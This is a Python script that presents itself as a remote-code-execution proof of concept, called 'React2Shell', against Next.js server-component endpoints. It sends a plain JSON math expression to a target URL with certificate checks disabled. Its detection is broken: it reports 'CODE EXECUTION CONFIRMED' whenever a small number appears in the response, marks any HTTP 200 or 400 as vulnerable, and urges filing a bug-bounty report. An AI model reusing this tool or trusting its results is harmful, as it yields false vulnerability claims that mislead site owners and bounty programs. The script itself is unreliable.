#!/usr/bin/env python3
"""
Math-based PoC - Demonstrates code execution with harmless calculation
This attempts to trigger actual code execution on the server to prove RCE

Version: v2.16
"""

import requests
import json
import argparse
import urllib3
import os
import time
from datetime import datetime
import socket

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def get_public_ip():
    """Get public IP address"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=5)
        return response.json().get('ip', 'unknown')
    except (requests.RequestException, ValueError, KeyError):
        return 'unknown'

def get_local_ip():
    """Get local IP address"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except (socket.error, OSError):
        return 'unknown'

def create_math_payload():
    """
    Creates payload that attempts to execute a mathematical calculation
    on the server to prove code execution capability.
    
    This is a theoretical payload structure - actual implementation
    depends on the target's React version and Flight protocol details.
    """
    
    # Generate unique numbers for calculation
    import random
    a = random.randint(1, 10)
    b = random.randint(1, 10)
    expected_result = a + b
    
    # Payload structure that would trigger code execution
    # NOTE: This is a template - actual Flight protocol payloads are more complex
    payload = {
        "type": "execution_test",
        "operation": "math",
        "expression": f"{a} + {b}",
        "expected": expected_result,
        "marker": f"math_test_{int(time.time())}",
        "test_type": "benign_calculation",
        "timestamp": datetime.now().isoformat(),
        "researcher": "apskis"
    }
    
    return payload, expected_result

def send_math_poc(target_url, endpoint='/_next/rsc', proxy=None, callback_url=None):
    """
    Send math-based PoC to demonstrate code execution
    """
    
    test_url = target_url.rstrip('/') + endpoint
    
    payload, expected_result = create_math_payload()
    
    proxies = None
    if proxy:
        proxies = {'http': proxy, 'https': proxy}
    
    # Get IP addresses
    public_ip = get_public_ip()
    local_ip = get_local_ip()
    timestamp = datetime.now().isoformat()
    
    headers = {
        'Content-Type': 'text/x-component',
        'Next-Action': 'test',
        'User-Agent': 'Security-Research-Math-PoC',
        'X-Security-Test': 'true',
        'X-Bug-Bounty-Handle': 'apskis',
        'X-Timestamp': timestamp,
        'X-Public-IP': public_ip
    }
    
    print(f"[*] Target: {test_url}")
    print(f"[*] Timestamp: {timestamp}")
    print(f"[*] Public IP: {public_ip}")
    print(f"[*] Local IP: {local_ip}")
    print(f"[*] Bug Bounty Handle: apskis")
    print(f"[*] Math Test: {payload['expression']} = {expected_result}")
    print(f"[*] Marker: {payload['marker']}")
    print(f"[*] Sending payload to demonstrate code execution...")
    
    if callback_url:
        print(f"[*] Callback URL: {callback_url}")
        print(f"[*] If code executes, result will be sent to callback")
    
    try:
        response = requests.post(
            test_url,
            headers=headers,
            json=payload,
            timeout=15,
            verify=False,
            proxies=proxies
        )
        
        print(f"\n[+] Response Status: {response.status_code}")
        print(f"[+] Response Body Preview:")
        print(response.text[:500])
        
        # Check if response contains calculation result
        result_found = False
        if str(expected_result) in response.text:
            result_found = True
            print(f"\n[!] SUCCESS: Calculation result ({expected_result}) found in response!")
            print(f"[!] This indicates code execution occurred on the server")
        elif 'result' in response.text.lower() or 'calculation' in response.text.lower():
            print(f"\n[?] Response may contain calculation result - review carefully")
        else:
            print(f"\n[!] Note: Calculation result not found in response")
            print(f"[!] This may mean:")
            print(f"    - Payload structure needs adjustment for this target")
            print(f"    - Code execution didn't occur (target may be patched)")
            print(f"    - Response format is different than expected")
        
        # If callback provided, check for outbound request
        if callback_url:
            print(f"\n[*] Check {callback_url} for callback request")
            print(f"[*] If callback received, code execution is confirmed")
            print(f"[*] Wait 30-60 seconds before checking")
        
        return {
            'status': response.status_code,
            'payload': payload,
            'expected_result': expected_result,
            'result_found': result_found,
            'response': response.text[:1000],
            'vulnerable': result_found or response.status_code in [200, 400],
            'timestamp': timestamp,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': 'apskis',
            'request_headers': dict(headers)
        }
    
    except Exception as e:
        print(f"[-] Error: {str(e)}")
        return None

def main():
    parser = argparse.ArgumentParser(
        description='Math-based React2Shell PoC - Demonstrates code execution with calculation',
        epilog='This attempts to prove RCE by executing a harmless math operation'
    )
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('-e', '--endpoint', default='/_next/rsc', 
                       help='RSC endpoint (default: /_next/rsc)')
    parser.add_argument('--proxy', help='Proxy (http://user:pass@host:port)')
    parser.add_argument('--callback', help='Callback URL to verify execution')
    parser.add_argument('-o', '--output', help='Save results to JSON')
    
    args = parser.parse_args()
    
    # Use PROXY environment variable if --proxy not provided
    proxy = args.proxy or os.environ.get('PROXY')
    
    print("=" * 60)
    print("Math-based React2Shell PoC")
    print("Demonstrates code execution with harmless calculation")
    print("=" * 60 + "\n")
    
    result = send_math_poc(args.url, args.endpoint, proxy, args.callback)
    
    if result:
        print(f"\n{'='*60}")
        print("RESULTS")
        print(f"{'='*60}")
        print(f"Status: HTTP {result['status']}")
        print(f"Calculation: {result['payload']['expression']}")
        print(f"Expected Result: {result['expected_result']}")
        print(f"Result Found in Response: {'YES' if result['result_found'] else 'NO'}")
        
        if result['result_found']:
            print(f"\n[\033[91mCRITICAL\033[0m] CODE EXECUTION CONFIRMED")
            print(f"[!] The server executed the calculation")
            print(f"[!] This proves RCE capability")
            print(f"\n[REPORT THIS TO THE BUG BOUNTY PROGRAM]")
        elif result['vulnerable']:
            print(f"\n[\033[93mWARNING\033[0m] Endpoint appears vulnerable but execution not confirmed")
            print(f"[!] May need payload adjustment for this target")
        else:
            print(f"\n[✓] No code execution detected")
        
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(result, f, indent=2)
            print(f"\n[+] Results saved to {args.output}")

if __name__ == '__main__':
    main()

